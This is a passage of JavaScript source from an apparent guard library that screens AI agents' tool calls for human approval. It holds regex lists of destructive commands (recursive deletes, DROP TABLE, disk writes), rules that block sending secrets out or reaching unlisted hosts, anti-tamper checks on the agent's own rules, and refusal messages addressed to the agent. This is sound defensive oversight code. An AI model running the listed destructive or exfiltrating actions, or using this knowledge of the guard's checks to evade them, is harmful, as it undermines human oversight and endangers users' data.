    if (program === "gh" && plain[0] === "api" && /\/pulls\/[^/\s]+\/merge\b/.test(said) && /(^|\s)(-X\s?|--method[\s=])PUT\b/i.test(words.join(" "))) return "merges a pull request (gh api)";
    if (PUBLISHERS.some(([name, does]) => name.test(program) && does.test(said)) && !/--registry[= ]https?:\/\/(localhost|127\.0\.0\.1)\b/.test(words.join(" "))) return `publishes a package (${program} ${/^twine$/.test(program) ? "upload" : program === "gem" ? "push" : "publish"})`;
    if (/^(vercel|vc)$/.test(program) && !words.some(word => /^-[hv]$/.test(word))) {
      const own = plainWords(words, /^(-[tSAQeb]|--(token|scope|cwd|name|local-config|global-config|env|build-env|meta|regions))$/); const [sub, next] = own;
      if (!VERCEL_LOOKS.test(sub ?? "") && !(VERCEL_GROUPS.test(sub ?? "") && /^(ls|list|inspect|pull)?$/.test(next ?? ""))) return VERCEL_GROUPS.test(sub ?? "") ? `changes ${sub} settings on Vercel (vercel ${sub} ${next})` : "deploys to Vercel (vercel)";
    }
    if (DEPLOYERS.some(([name, does]) => name.test(program) && does.test(said)) && !(/^(kubectl|oc|helm)$/.test(program) && words.some((word, index) => LOCAL_CLUSTER.test(/^--(?:kube-)?context=(.+)$/.exec(word)?.[1] ?? (/^--(kube-)?context$/.test(words[index - 1] ?? "") ? word : "")))))
      return `deploys or changes a running system (${program} ${said.split(" ").slice(0, /^(rollout|secrets|functions|db|pages)$/.test(plain[0]) ? 2 : 1).join(" ")})`;
    const url = words.join(" ");
    if (/^(sendmail|msmtp|ssmtp|swaks)$/.test(program) && !words.some(word => /^(-b[pvi]|-q\S*|--(serverinfo|configure))$/.test(word))) return `${MAILS} (${program})`;
    if ((/^(mail|mailx|mutt|neomutt)$/.test(program) && words.some(word => word === "-s" || (!word.startsWith("-") && /^[^\s@/]+@[^\s@/]+$/.test(word)))) || program === "send-mailmessage") return `${MAILS} (${program})`;
    if (program === "aws" && /^(ses|sesv2) send-\S*email/.test(said)) return `${MAILS} (aws ${plain[0]})`;
    if (program === "himalaya" && /\b(send|reply|forward)\b/.test(said)) return `${MAILS} (himalaya)`;
    if (program === "curl" && /\bsmtps?:\/\//i.test(url)) return `${MAILS} (curl)`;
    if (sendsHttp(program, words)) { if (MAIL_ENDPOINT.test(url)) return `${MAILS} (${program})`; if (MONEY_ENDPOINT.test(url)) return `${PAYS} (${program})`; }
    if (program === "stripe" && STRIPE_MONEY.test(plainWords(words, /^(-d|-e|--(data|expand|api-key|project-name|stripe-account|idempotency))$/).join(" "))) return `${PAYS} (stripe)`;
    if ((/^(solana|spl-token)$/.test(program) && plain[0] === "transfer") || (program === "cast" && plain[0] === "send")) return `${PAYS} (${program} ${plain[0]})`;
  }
  return null;
}

const TOOL_LOOKS = /^(get|list|search|read|fetch|find|view|describe|show|count|lookup|retrieve|query|check|status|download|validate|verify|preview|estimate|quote|calculate|draft|compose|summari[sz]e|analy[sz]e|watch|wait|help|is|has|can)$/;
const MAIL_WORD = /^(e?mails?|gmail|mailgun|sendgrid|resend|postmark|outlook|ses|smtp|mailchimp|agentmail|newsletter|imap)$/;
const PAY_SERVER = /^(stripe|paypal|braintree|square|adyen|wise|coinbase|mollie|razorpay|klarna|revolut|mercury|venmo|wallet|payments?|billing)$/;
const MONEY = /^(money|funds|usdc?|usdt|eur|eth|sol|btc|crypto|cash|balance|tokens?|coins?|payments?)$/;
const DOES = /^(create|make|send|submit|execute|confirm|capture|process|initiate|issue|approve|place|cancel|complete|finalize|pay|trigger|start|update|void|reverse)$/;
const BROWSER = /browser|playwright|puppeteer|chrome|computer|selenium|stagehand|webdriver/i;
const BROWSER_ACTS = /^(click|tap|submit|fill|type|act|press|select|evaluate|execute|run|form|doubleclick|dblclick|double)$/;
const PURCHASE = /\b(check ?out|buy( it)? now|buy|purchase|place (your |the |my |an )?order|pay|confirm (and pay|(your |the )?(order|purchase|payment))|complete (your |the )?(order|payment|purchase)|submit (your |the )?(order|payment)|subscribe( now)?|start (my |your )?(subscription|membership)|card ?number|cvv|cvc)\b/;
const spaced = value => String(value).replace(/([a-z0-9])([A-Z])/g, "$1 $2").toLowerCase().replace(/[^a-z0-9]+/g, " ").trim();
function toolExternal(tool, args) {
  const pieces = String(tool ?? "").split(/__|:/); const own = spaced(pieces.length > 1 ? pieces.slice(isMcpTool(tool) ? 2 : 1).join(" ") || pieces[pieces.length - 1] : pieces[0]).split(" "); const server = spaced(pieces.length > 1 ? pieces.slice(isMcpTool(tool) ? 1 : 0, isMcpTool(tool) ? 2 : 1).join(" ") : "").split(" ");
  const has = pattern => own.some(word => pattern.test(word)); const around = pattern => has(pattern) || server.some(word => pattern.test(word));
  const fields = fieldsOf(args).map(([key, value]) => [plainKey(key), value]);
  if (BROWSER.test(`${server.join(" ")} ${own.join(" ")}`)) {
    if (!has(BROWSER_ACTS)) return null;
    // What is typed into a field is data; what the field or the button is called says what happens. A script has to click or submit something.
    const typed = has(/^(fill|type|form)$/); const script = has(/^(evaluate|execute|run)$/);
    const seen = fields.filter(([key, value]) => typeof value === "string" && !(typed && /^(text|value|content)$/.test(key))).map(([, value]) => value);
    const hit = seen.filter(value => !script || !/[({;]/.test(value) || /\b(click|submit|requestSubmit)\b/i.test(value)).map(value => PURCHASE.exec(spaced(value))?.[0]).find(Boolean);
    return hit ? `may buy or pay for something in the browser ("${hit}")` : null;
  }
  // Generic HTTP tools, by the address and the method.
  const url = fields.filter(([key, value]) => /^(\w*url|endpoint|uri|path)$/.test(key) && typeof value === "string").map(([, value]) => (/^\/v\d\//.test(value) && server.includes("stripe") ? `api.stripe.com${value}` : value)).join(" ");
  const method = String(fields.find(([key]) => key === "method" || key === "httpmethod")?.[1] ?? (has(/^(post|put|patch)$/) ? "POST" : ""));
  if (/^(post|put|patch)$/i.test(method)) { if (MAIL_ENDPOINT.test(url)) return MAILS; if (MONEY_ENDPOINT.test(url)) return PAYS; }
  if ((TOOL_LOOKS.test(own[0]) && !own.includes("and")) || /^(cancel|unsend|delete|test)$/.test(own[0]) && !around(PAY_SERVER) && !has(/^(subscriptions?|payments?|orders?)$/)) return null;
  // A draft is only written, not sent (create_draft, draft_reply); create_and_send_draft and send_draft do send.
  const drafts = own.includes("draft") && !own.includes("and") && !/^(send|resend)$/.test(own[0] ?? "");
  const sends = has(/^(send|reply|forward|resend)$/) && !drafts;
  if (sends && (around(MAIL_WORD) || (own.includes("send") && fields.some(([key]) => /^(to|email|emails|toemail|emailaddress|recipients?|cc|bcc)$/.test(key))))) { if (!has(MONEY)) return `${MAILS} or a message (${own.join("_")})`; }
  if (around(/^(git|github|gitlab|gitea|bitbucket)$/) || own.join("_") === "merge_pull_request") {
    if (/^(git )?push\b/.test(own.join(" "))) return `pushes to a remote (${own.join("_")})`;
    if (/^(accept )?merge (pull|pr|mr|merge)\b/.test(own.join(" "))) return `merges a pull request (${own.join("_")})`;
  }
  if (own[0] === "deploy" || /^(create|trigger|promote) deployment\b/.test(own.join(" "))) return `deploys or changes a running system (${own.join("_")})`;
  if (/^publish (package|npm|release)\b/.test(own.join(" "))) return `publishes a package (${own.join("_")})`;
  const name = own.join(" "); const amount = fields.some(([key]) => /^(amount|amountusd|price|total|currency)\w*$/.test(key)); const files = around(/^(git|github|gitlab|gitea|bitbucket|files?|filesystem|repo|repository|branch|issue|svn|ownership|domain)$/) || fields.some(([key]) => /^(branch|ref|commit|path)$/.test(key));
  const pays = has(/^(pay|purchase|buy|withdraw|payout|refund)$/) || (own.includes("checkout") && !files) || (has(/^wire$/) && (own.length === 1 || has(/^(transfer|money|funds)$/)))
    || (has(/^(transfer|send|swap|tip|donate)$/) && !files && (has(MONEY) || ((amount || around(PAY_SERVER)) && has(/^(transfer|swap|tip|donate)$/))))
    || (has(DOES) && has(/^(payments?|payouts?|refunds?|charges?|transfers?|subscriptions?|orders?|purchases?|withdrawals?|paymentintent|intent)$/) && !files && !has(/^(link|links|method|methods|page|note|notes|comment|email)$/))
    || (own[0] === "charge" && (amount || around(PAY_SERVER) || has(/^(customer|card|user|account)$/))) || (has(/^(pay|finalize|send)$/) && has(/^invoices?$/));
  return pays ? `${PAYS} (${own.join("_")})` : null;
}

/** The action outside this machine that a call takes, as the rest of a sentence that starts with "This call" ("pushes commits to a remote"), or
 *  null. `branchOf(folder)` gives the current branch, for git merge. @param {{ tool?: string, args?: unknown }} call
 *  @param {{ branchOf?: (folder: string | null) => string | null }} [options] @returns {string | null} */
export function externalAction({ tool = "", args } = {}, options = {}) {
  const command = isMcpTool(tool) ? null : shellCommand(tool, args); if (command !== null) return shellExternal(command, options);
  if (!isMcpTool(tool) && (FILE_WRITE_TOOL.test(String(tool)) || /^(Read|Glob|Grep|WebFetch|WebSearch|Task|Agent|Skill|TodoWrite|SendMessage)$/.test(String(tool)))) return null;
  const lines = isMcpTool(tool) ? mcpFields(tool, args).commands : [];
  for (const { line } of lines) { const found = shellExternal(line, options); if (found) return found; }
  return toolExternal(tool, args);
}
/** confirm_external_actions: "ask", "warn", "observe" or null when it is off. true and a section without a mode ask; mode: enforce asks too.
 *  @param {unknown} value @returns {"ask" | "warn" | "observe" | null} */
export function confirmMode(value) {
  if (value === true) return "ask";
  if (value === null || typeof value !== "object" || value.enabled === false) return null;
  return value.mode === "warn" || value.mode === "observe" ? value.mode : "ask";
}

// ---------- test runs ----------
const TEST_PROGRAM = /^(pytest|py\.test|vitest|jest|mocha|ava|tap|rspec|phpunit|pest|tox|nox|ctest|unittest|nose2|nextest)$/;
/** Does a command line run a test suite? @param {string} command */
export function runsTests(command) {
  return wholePipelines(heredocs(String(command)).rest).flat().some(part => {
    const { program, words } = launched(part); const plain = plainWords(words, TOOL_VALUE); const said = plain.join(" ");
    if (words.some(word => /^--(help|version|collect-only|listTests)$/.test(word))) return false;
    if (/^(npm|pnpm|yarn|bun)$/.test(program)) return /^(t|tst|(run(-script)? )?test\S*)(\s|$)/.test(said);
    return TEST_PROGRAM.test(program) || (/^(cargo|go|dotnet|deno|swift|make|playwright|cypress|zig)$/.test(program) && /^(test|nextest|run)\b/.test(said) && !/^(cargo|go|dotnet|deno|swift|zig) run/.test(`${program} ${said}`))
      || (program === "node" && words.some(word => /^--test(=|$)/.test(word))) || (/^(mvn|mvnw|gradle|gradlew)$/.test(program) && plain.some(word => /^(:?\S*:)?(test|verify|check)$/.test(word)))
      || (/^(php|py(thon[\d.]*)?)$/.test(program) && (/^(artisan|\S*manage\.py) test\b/.test(said) || TEST_PROGRAM.test(baseName(plain[0] ?? "")))) || (/^(rails|rake)$/.test(program) && /^(test|spec)\b/.test(said));
  });
}

// ---------- scripts a command starts ----------
const SCRIPT_RUNNER = /^((ba|z|da|k)?sh|source|\.|node|deno|bun|tsx|ts-node|py(thon[\d.]*)?|pwsh|powershell|ruby|perl|php|call)$/;
const SHELL_WITH_FLAGS = /^(ba|z|da|k)?sh$/;
const SCRIPT_NAME = /\.(sh|bash|zsh|ps1|psm1|py|[cm]?[jt]s|rb|pl|php|cmd|bat)$/i;
const RUNNER_VALUE = /^(-r|-W|-X|--(require|import|loader|experimental-loader|env-file|conditions)|-(ExecutionPolicy|ep|ex|Version|WindowStyle|OutputFormat|InputFormat|ConfigurationName))$/i;
/** The script files a command line starts, with the folder it is in by then: bash ./x.sh, node x.mjs, pwsh -File x.ps1, ./x.sh.
 *  @param {string} command @returns {{ path: string, folder: string[] }[]} `folder`: the cd steps before it */
export function startedScripts(command) {
  const out = []; const folder = [];
  for (const part of wholePipelines(heredocs(String(command)).rest).flat()) {
    const { program, words, text } = part; const own = ownWords(words);
    if (/^(cd|pushd|set-location|sl|push-location)$/.test(program)) { const to = own.find(word => !word.startsWith("-")); if (to) folder.push(to); continue; }
    if (SCRIPT_RUNNER.test(program)) {
      // A syntax check starts nothing; a test runner starts tests, which clean up after themselves.
      if (own.some(word => /^(--check|--syntax-check|--test(=.*)?)$/.test(word)) || (/sh$/.test(program) && own[0] === "-n") || inlineCode(part) !== null) continue;
      // In sh -e means "stop at the first error" and -o takes a value; in node, perl and PowerShell -e is code.
      const sh = SHELL_WITH_FLAGS.test(program); const code = sh ? /^-\w*c$/ : /^-(m|\w*c|command|e|en\w*)$/i; const takesValue = word => (sh ? /^[-+]\w*o$/.test(word) : RUNNER_VALUE.test(word));
      let at = 0; while (at < own.length && (own[at].startsWith("-") || (sh && own[at].startsWith("+")) || (/^(deno|bun)$/.test(program) && own[at] === "run"))) { if (code.test(own[at]) && !takesValue(own[at])) { at = own.length; break; } at += takesValue(own[at]) ? 2 : 1; }
      if (own[at] && (SCRIPT_NAME.test(own[at]) || !/^(node|deno|bun|php)$/.test(program))) out.push({ path: own[at], folder: [...folder] });
      continue;
    }
    // find . -exec bash x.sh {} ;: the words after -exec are a command line of their own.
    if (program === "find") {
      const at = own.findIndex(word => /^-(exec|execdir|ok|okdir)$/.test(word)); if (at < 0) continue;
      const inner = []; for (const word of own.slice(at + 1)) { if (/^[\\;+;]+$/.test(word)) break; inner.push(word === "{}" ? "x" : word); }
      out.push(...startedScripts(inner.join(" ")).map(item => ({ ...item, folder: [...folder] }))); continue;
    }
    // The program itself, as it is written: ./x.sh, .\x.ps1, scripts/clean.
    const at = text.indexOf(program) >= 0 ? text : ""; const word = shellTokens(at.replace(/^[\s{}()&!]+/, "")).find(item => baseName(item).toLowerCase().replace(/\.(exe|cmd|bat)$/, "") === program);
    if (word && (/[\\/]/.test(word) || SCRIPT_NAME.test(word)) && !/^\/(usr\/)?(local\/)?s?bin\//.test(word)) out.push({ path: word, folder: [...folder] });
  }
  return out;
}
/** The inline programs of a command line (python -c, node -e...). @param {string} command @returns {{ program: string, code: string }[]} */
export const inlinePrograms = command => wholePipelines(heredocs(String(command)).rest).flat().flatMap(part => {
  const code = inlineCode(part); if (code !== null) return [{ program: part.program, code }];
  if (!/^((ba|z|da|k)?sh|pwsh|powershell|cmd)$/.test(part.program)) return [];
  const outer = shellSubstitutions(part.text).map(inner => inner.trim()); return nestedCommands(part.text).filter(inner => !outer.includes(inner)).map(inner => ({ program: part.program, code: inner }));
});

const WIPES = [
  [/\brm\s+(?:-[\w-]+\s+)*(?:-[a-zA-Z]*[rR][a-zA-Z]*|--recursive)\b[^\n;&|]*/, "rm -r"], [/\b(?:Remove-Item|ri)\b[^\n;|]*\s-Recurse\b[^\n;|]*/i, "Remove-Item -Recurse"], [/\b(?:rd|rmdir|del)\s+(?:\/[a-z]\s+)*\/s\b[^\n&|]*/i, "rd /s"],
  [/\bshutil\s*\.\s*rmtree\s*\([^\n]*|(?<![.\w])rmtree\s*\([^\n]*/, "shutil.rmtree"], [/\b(?:rm|rmSync|rmdir|rmdirSync)\s*\([^;]{0,400}?\brecursive["']?\s*:\s*(?:true|1|!0)/, "fs.rm with recursive"],
  [/\brimraf(?:\.sync|Sync)?\s*\([^\n]*|\b(?:fse|fsExtra|fs)\.(?:remove|removeSync|emptyDir|emptyDirSync)\s*\([^\n]*|(?<=require\(\s*["']fs-extra(?:\/promises)?["']\s*\))\.(?:remove|removeSync|emptyDir|emptyDirSync)\s*\([^\n]*/, "rimraf"], [/\bFileUtils\.(?:rm_rf?|rm_r|remove_dir|remove_entry\w*)\b[^\n]*/, "FileUtils.rm_rf"],
  [/\bfind\b[^\n;|]*\s-delete\b|\bfind\b[^\n|]*\s-exec(?:dir)?\s+(?:\/bin\/)?rm\b/, "find -delete"], [/\bDirectory\]::Delete\s*\([^\n]*,/i, "Directory.Delete"], [/\bxargs\b[^\n;|]*\s(?:\/bin\/)?rm\b[^\n;|]*/, "xargs rm"],
  [/\brsync\b[^\n;|]*\s--(?:del\b|delete|remove-source-files)[^\n;|]*/, "rsync --delete"], [/\brobocopy\b[^\n]*\s\/(?:mir|purge)\b/i, "robocopy /MIR"], [/\brclone\s+(?:sync|purge)\b[^\n;|]*/, "rclone sync"], [/\baws\s+s3\s+(?:sync\b[^\n;|]*\s--delete\b|rm\b[^\n;|]*\s--recursive\b|rb\b)/, "aws s3 --delete"], [/\bgsutil\b[^\n;|]*\srsync\b[^\n;|]*\s-[a-zA-Z]*d\b/, "gsutil rsync -d"],
  [/\bDROP\s+(?:TABLE|DATABASE|SCHEMA)\s+(?:IF\s+EXISTS\s+)?["'`\w$[{]/i, "DROP TABLE"], [/\bTRUNCATE\s+TABLE\s+["'`\w$[{]|\bTRUNCATE\s+["`\w]+\s*(?:;|["'`)]|$)/im, "TRUNCATE"], [/\bDELETE\s+FROM\s+["`\w.]+\s*(?:;|["'`)]|$)/im, "DELETE without WHERE"], [/\bdropDatabase\s*\(|\.deleteMany\s*\(\s*(?:\{\s*\}\s*)?\)/, "dropDatabase"],
  [/\bgit\s+(?:-C\s+\S+\s+)?(?:clean\s+-[a-zA-Z]*f|reset\s+--hard|worktree\s+remove\s[^\n;|]*(?:-f\b|--force))/, "git clean -f or reset --hard"], [/\bmkfs(?:\.\w+)?\s|\bdd\s+[^\n]*\bof=\/dev\//, "a disk write"],
];
const REBUILT_FOLDER = /(^|[\\/])(dist|build|out|coverage|node_modules|\.next|\.turbo|\.cache|\.parcel-cache|__pycache__|\.pytest_cache|target|tmp|temp|\.tmp)([\\/]|$)/i;
/** What a script deletes: a name such as "rm -r", or null. `rebuilt`: every delete names a folder that a build makes again (dist, coverage...).
 *  Fixed patterns over the text without comments; a delete put together at run time, or in a library, is not seen.
 *  @param {string} source @param {{ hash?: boolean }} [options] `hash`: # starts a comment @returns {{ found: string[], rebuilt: boolean } | null} */
export function scriptDeletes(source, { hash = true } = {}) {
  const text = hash ? String(source).replace(/(^|\s)#(?!!).*$/gm, "$1").replace(/<#[\s\S]*?#>/g, "") : String(source).replace(/\/\*[\s\S]*?\*\//g, " ").replace(/(^|[\s;{}),])\/\/.*$/gm, "$1");
  const found = []; let rebuilt = true;
  for (const [pattern, name] of WIPES) for (const [hit] of text.matchAll(new RegExp(pattern.source, `${pattern.flags}g`))) {
    if (!found.includes(name)) found.push(name);
    const names = hit.replace(/\brecursive\b[\s\S]*$/, "").replace(/^[\w.\]:-]+(\s*\()?/, "").split(/[\s"'`(),{}]+/).filter(word => /\w/.test(word) && !/^-/.test(word) && !/^(force|true|false|recursive:?|path|join|resolve|__dirname|root|import|meta|dirname|url|new|await|fs|process|cwd|&&)$|^(path|process|import)\./.test(word));
    if (!names.length || /[$*]|\.\./.test(hit) || !names.every(word => REBUILT_FOLDER.test(word)) || !/rm|Remove-Item|rmtree|rimraf|rd/.test(name)) rebuilt = false;
  }
  return found.length ? { found, rebuilt } : null;
}

// Optional (all off when omitted, so the decision is unchanged): egress { denyAll, allowHosts } refuses calls to
// hosts outside the list; blockBackgroundDaemons refuses commands that start unsupervised persistent processes; the
// boundary rules above; anti_tamper (true or { allow }) puts changes to the agent's rules and the guard's files to a
// person; confirm_external_actions does so for pushes, deployments, mails and payments; allowed_roots refuses writes outside those folders; sql_guard (true or { mode: "enforce" }) refuses the destructive
// database calls that are a question otherwise; secret_guard (the same, or { allow: [paths] }) does so for a key written into a file. None of them weakens another rule: a listed command that is destructive still needs a human.
/** @typedef {{ approval_isolation?: boolean | { policy_files?: string[] }, spend_vault?: { max_per_call_usd?: number, max_total_usd?: number, spent_usd?: number },
 *   action_ttl?: boolean | { now_ms?: number, max_age_ms?: number }, allowed_commands?: string[], allowed_commands_mode?: "ask" | "deny",
 *   write_boundary?: boolean | { enabled?: boolean, allow_test_runners?: string[], writable_scratch_dirs?: string[], source_paths?: string[] },
 *   per_call_cap_usd?: number, action_ttl_sec?: number, anti_tamper?: boolean | { allow?: string[] }, allowed_roots?: string[], sql_guard?: boolean | { mode?: string },
 *   secret_guard?: boolean | { mode?: string, allow?: string[] }, confirm_external_actions?: boolean | { mode?: string } }} BoundaryOptions */
/** @param {{ tool?: string, args?: unknown, network?: boolean, egress?: { denyAll?: boolean, allowHosts?: string[] }, blockBackgroundDaemons?: boolean } & BoundaryOptions} [call] */
export function classifyCall(call = {}) {
  const { tool = "", args } = call; const verdict = classifyPlain(call);
  if (verdict.decision === "deny") return verdict;
  // Every other reading of a command line (commandReadings) goes through the same rules; the strictest answer counts, the plain one first.
  const command = isMcpTool(tool) ? null : shellCommand(tool, args);
  const lines = command !== null ? [command] : isMcpTool(tool) ? mcpFields(tool, args).commands.map(item => item.line) : [];
  let asked = verdict.decision === "ask" ? verdict : null; let hidden = null;
  // A cap, an expiry date, a write rule or a list of exact commands is about the call as it was made, so those stay with it.
  const { egress, blockBackgroundDaemons, sql_guard, sqlGuard, secret_guard, secretGuard, anti_tamper, antiTamper, approval_isolation, approvalIsolation, allowed_roots, allowedRoots, confirm_external_actions, confirmExternalActions } = call;
  const rules = { egress, blockBackgroundDaemons, sql_guard, sqlGuard, secret_guard, secretGuard, anti_tamper, antiTamper, approval_isolation, approvalIsolation, allowed_roots, allowedRoots, confirm_external_actions, confirmExternalActions };
  for (const line of lines) {
    const read = allReadings(line); hidden ??= read.hidden;
    for (const { command: inner } of read.commands) { const found = classifyPlain({ tool: "Bash", args: { command: inner }, ...rules }); if (found.decision === "deny") return found; if (found.decision === "ask") asked ??= found; }
  }
  return asked ?? (hidden ? { decision: "ask", rule: "hidden_code", reason: `This ${hidden}. A human must approve it before it runs.` } : verdict);
}
// What only the other readings of a shell call show, for createGuard: a question or a refusal, or null.
function disguised({ tool, args }) {
  if (isMcpTool(tool) || shellCommand(tool, args) === null) return null;
  const found = classifyCall({ tool, args });
  return found.decision === "allow" || classifyPlain({ tool, args }).decision === found.decision ? null : found;
}
/** One command line or call as it is written. @type {(call?: { tool?: string, args?: unknown, network?: boolean, egress?: { denyAll?: boolean, allowHosts?: string[] }, blockBackgroundDaemons?: boolean } & BoundaryOptions) => { decision: string, rule: string | null, reason: string }} */
function classifyPlain({ tool = "", args, network, egress, blockBackgroundDaemons, ...options } = {}) {
  // An MCP call can split a command over fields ({ command: "git", args: ["push", "--force"] }): the joined line is read too.
  const lines = isMcpTool(tool) ? mcpFields(tool, args).commands.map(item => item.line) : [];
  const body = [tool, scanText(args), ...lines].join("\n");
  const sent = secretSend({ tool, args, network });
  if (sent?.sure) return { decision: "deny", rule: "secret_exfiltration", reason: `This call would send ${sent.what} over the network or into git. Do not send secrets; tell the user instead.` };
  // The wider net: a network call that has a key or the name of a credential file anywhere in it. Not for the text of a file, and in an
  // MCP call a file is a path, not a word in a message.
  const mcp = isMcpTool(tool); const files = mcp ? fileMentions(tool, args) : body.replace(/\.env\.(example|sample|template|dist)\b/gi, "");
  const outbound = network === true || (!mcp && !FILE_WRITE_TOOL.test(String(tool)) && (NETWORK_TOOL.test(tool) || NETWORK_COMMAND.test(body))) || (mcp && (OUTWARD_TOOL.test(tool) || NETWORK_COMMAND.test(lines.join("\n"))));
  if (outbound && ((!mcp && hasKey(body)) || SECRET_FILES.test(files)))
    return { decision: "deny", rule: "secret_exfiltration",
      reason: "This call would send secrets (API keys, .env, private keys) over the network. Do not send them; tell the user instead." };
  if (egressActive(egress)) {
    const hosts = callHosts(tool, args, scanText(args));
    const host = blockedHost(hosts, egress);
    if (host) return { decision: "deny", rule: "egress", reason: `This call contacts ${host}, which is not on the egress allowlist. Do not reach other hosts; tell the user instead.` };
    if (egress.denyAll === true && network === true && hosts.length === 0)
      return { decision: "deny", rule: "egress", reason: "This is a network call with no visible host, and outbound traffic is denied (egress denyAll). Tell the user instead." };
  }
  if (blockBackgroundDaemons === true) {
    const daemon = backgroundDaemon([scanText(args), ...lines].join("\n"));
    if (daemon) return { decision: "deny", rule: "background_daemon", reason: `This starts a process that keeps running unsupervised (${daemon}). Run it in the foreground, or ask the user.` };
  }
  const rules = boundaryRules(options);
  const selfApproved = rules.isolation && selfApproval({ tool, args }, rules.isolation);
  if (selfApproved) return { decision: "deny", rule: "approval_isolation", reason: selfApproved };
  const stale = rules.ttl && staleAction({ tool, args }, rules.ttl);
  if (stale) return { decision: "deny", rule: "action_ttl", reason: stale };
  const overCap = rules.vault && vaultRefusal(spendAmount({ tool, args }), rules.vault);
  if (overCap) return { decision: "deny", rule: "spend_vault", reason: overCap };
  const around = shellWriteBreach({ tool, args }, rules.writes);
  if (around) return { decision: "deny", rule: "shell_write_boundary", reason: around };
  const unlisted = rules.commands !== null && commandNotListed({ tool, args }, rules.commands.list);
  if (unlisted && rules.commands?.deny) return { decision: "deny", rule: "allowed_commands", reason: `${NOT_LISTED} Do not run it; tell the user instead.` };
  const roots = listOfText(option(options, "allowed_roots"));
  const outside = roots.length ? writesOutside({ tool, args }, roots) : null;
  if (outside) return { decision: "deny", rule: "scope_drift", reason: `This writes ${outside}, outside the folders this task may change. Stay inside them, or ask the user.` };
  if ((mcp ? lines : [shellCommand(tool, args)].filter(Boolean)).some(unresolvedDelete)) return { decision: "deny", rule: "unresolved_delete", reason: UNRESOLVED };
  const mutation = databaseMutation({ tool, args });
  if (mutation && mutation.rule !== "sql_production" && refusesSql(option(options, "sql_guard"))) return { decision: "deny", rule: mutation.rule, reason: `This ${mutation.what}. The policy refuses that (sql_guard). Do not run it; tell the user instead.` };
  const guardKeys = option(options, "secret_guard");
  const written = secretWrite({ tool, args }, { allow: listOfText(guardKeys?.allow) });
  const intoFile = written && `This writes ${written.what} into ${written.path}. Keep it in .env or a secret store and read it from there.`;
  if (enforces(guardKeys) && (written || sent)) return { decision: "deny", rule: written ? "hardcoded_secret" : "secret_exfiltration", reason: `${intoFile || `This MCP call carries ${sent?.what}.`} The policy refuses that (secret_guard). Tell the user instead.` };
  const tamper = option(options, "anti_tamper");
  const tampered = tamper ? tampersWith({ tool, args }, { allow: listOfText(tamper === true ? [] : tamper.allow) }) : null;
  if (tampered) return { decision: "ask", rule: "anti_tamper", reason: `${tampered} holds the agent's rules or guard. A human must confirm changes to it.` };
  // MCP tools and database clients get a rule name of their own; a tool under any other name keeps the older one, "destructive".
  if (mutation) return { decision: "ask", rule: isMcpTool(tool) || shellCommand(tool, args) !== null ? mutation.rule : "destructive", reason: `This ${mutation.what}. A human must approve it before it runs.` };
  if (sent) return { decision: "ask", rule: "secret_exfiltration", reason: `This MCP call carries ${sent.what}, and the guard cannot tell where the server sends it. A human must approve it before it runs.` };
  if (written) return { decision: "ask", rule: "hardcoded_secret", reason: `${intoFile} A human must approve it before it runs.` };
  const [plain, sql] = [false, true].map(only => [tool, patternText(tool, args, only), ...lines.map(line => withoutHarmlessSql(withoutData(line)))].join("\n"));
  const shell = mcp ? lines : [shellCommand(tool, args)].filter(Boolean);
  if (DEFAULT_DESTRUCTIVE.some(pattern => pattern.test(SQL_DESTRUCTIVE.includes(pattern) ? sql : plain)) || shell.some(destroysFiles))
    return { decision: "ask", rule: "destructive", reason: "Destructive or irreversible action. A human must approve it before it runs." };
  const opened = shell.length && !mcp ? body.split(shell[0]).join(withoutLooks(shell[0])) : mcp ? files : body;
  if (SECRET_ACCESS.test(opened) || shell.some(opensSecret))
    return { decision: "ask", rule: "secret_access",
      reason: "This opens a credential file (.env, SSH key, cloud credentials). A human must approve it; agents should not read secrets they were not given." };
  const mirrored = shell.map(mirrorIn).find(Boolean);
  if (mirrored) return { decision: "ask", rule: "mirror_delete", reason: `This ${mirrored}. A human must approve it before it runs.` };
  const external = confirmMode(option(options, "confirm_external_actions")) === "ask" ? externalAction({ tool, args }) : null;
  if (external) return { decision: "ask", rule: "external_action", reason: `This ${external}. A human must approve it before it runs.` };
  if (unlisted) return { decision: "ask", rule: "allowed_commands", reason: `${NOT_LISTED} A human must approve it before it runs.` };
  return { decision: "allow", rule: null, reason: "No guard rule matched. Your own permissions still apply." };
}

const SEVERITY = { none: 0, low: 1, medium: 2, high: 3 };
export function scanUntrusted(input) {
  const body = typeof input === "string" ? input : scanText(input);
  const findings = [];
  for (const { rule, severity, test, why } of UNTRUSTED_RULES) {
    const match = test.exec(body);
    if (!match) continue;
    const start = Math.max(0, match.index - 40);
    const excerpt = body.slice(start, match.index + Math.min(match[0].length, 160) + 40).replace(new RegExp(HIDDEN_CHARS.source, "gu"), "\u2423").replace(/\s+/g, " ").trim();
    findings.push({ rule, severity, why, excerpt: excerpt.length > 240 ? `${excerpt.slice(0, 237)}…` : excerpt });
  }
  const risk = findings.reduce((top, finding) => SEVERITY[finding.severity] > SEVERITY[top] ? finding.severity : top, "none");
  return { risk, findings };
}
const sha256 = value => createHash("sha256").update(value, "utf8").digest("hex");

// Hash of one journal entry: sha256(prev + JSON of the fields in this exact order). The browser verifier uses the same rule.
export function entryHash(entry) {
  const body = JSON.stringify({ seq: entry.seq, ts: entry.ts, tool: entry.tool, args: entry.args, outcome: entry.outcome,
    code: entry.code, costUsd: entry.costUsd, prev: entry.prev });
  return sha256(`${entry.prev}${body}`);
}

export function verifyJournal(lines) {
  let prev = "genesis";
  const entries = (Array.isArray(lines) ? lines : String(lines).split("\n")).filter(line => line.trim());
  for (let index = 0; index < entries.length; index++) {
    let entry;
    try { entry = JSON.parse(entries[index]); } catch { return { ok: false, entries: index, brokenAt: index, reason: "not JSON" }; }
    if (entry.seq !== index || entry.prev !== prev || entryHash(entry) !== entry.hash)
      return { ok: false, entries: index, brokenAt: index, reason: entry.prev !== prev ? "chain broken" : "entry altered" };
    prev = entry.hash;
  }
  return { ok: true, entries: entries.length };
}

// Ready-made approve() that asks a human through AgentLeisure approvals: creates a request, hands the link to
// onRequest (or posts it to a Slack/Discord webhook), then waits for the decision. Anything but "approved" is a no.
//   const guard = createGuard({ approve: agentLeisureApprover({ apiKey: process.env.AGENTLEISURE_KEY,
//     notifyUrl: process.env.SLACK_WEBHOOK_URL, onRequest: url => console.log("Approve:", url) }) });
export function agentLeisureApprover({ apiKey, baseUrl = "https://agentleisure.com", notifyUrl, ttlMinutes = 30,
  timeoutSeconds = 600, pollSeconds = 3, onRequest = url => console.error(`[agent-guard] approval needed: ${url}`) } = {}) {
